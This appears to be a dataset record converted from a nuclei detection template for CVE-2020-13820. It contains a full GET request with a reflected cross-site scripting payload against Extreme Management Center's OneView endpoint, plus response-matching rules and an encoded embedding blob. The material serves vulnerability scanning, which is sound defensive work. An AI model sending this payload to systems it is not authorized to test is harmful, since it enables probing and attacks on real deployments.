# Slot: b5ef9c603dbfcf01
## Domain
security/nuclei/medium

## Invariant
Extreme Management Center 8.4.1.24 - Cross-Site Scripting

## Context
tags: cve2020, cve, xss, extremenetworks, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2020/CVE-2020-13820.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/OneView/view/center?a%27+type%3d+%27text%27+autofocus+onfocus%3d%27alert(document.domain)']

## Gate
- word part=body values=["autofocus onfocus='alert(document.domain)", 'Extreme Management Center'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4/IC+iL38Avz/Rn8BwoKCfoXEAUTDgvk7wsB9f3IAvP+ARIA+v8IEg4S9gXv9QH6AfsY+f4NA/sWAOsH/QLNGAUS9fPtBPz99SARDAbsAvr6/QTxDQUBFx0B9O8m+ez7HAH7f/gD8/wVBO7mB///BBjiBur8A/8FCf8U/AgO+Bb5BQQC+QUGBQIBC/4ACwbg+hTzBPTuBhXuAewHEvzz/Qvx/TgI0f4RAwLt8AfxAvkDCfcYAP/sHwf4+/j9AO7q+AgKCw4GCecqG///5gb/7gYQ+AEW+uYB/CgU//gW74717ATz/Ar2/wYdGffQ/AcO6vMIA/Ht+gL+J/gK8wT/D9oJBf0QBgDv/PzmCP37/wX5/Qf9DQoA6wD//BL05/YQAQ/vIPLvHPsIAw3q9vMOBwUK+/4K8fwOAPbl6+8GAK4CDwT3+QLr9hQUCQMH/BoU9wb+/gI1DQMK7hQK/vv/EQMJBgsAFQXy+fz5/vAE/wbi+Pzw+AkQD/Xv9QgECAbp

## Metadata
- source: marked
- severity: medium
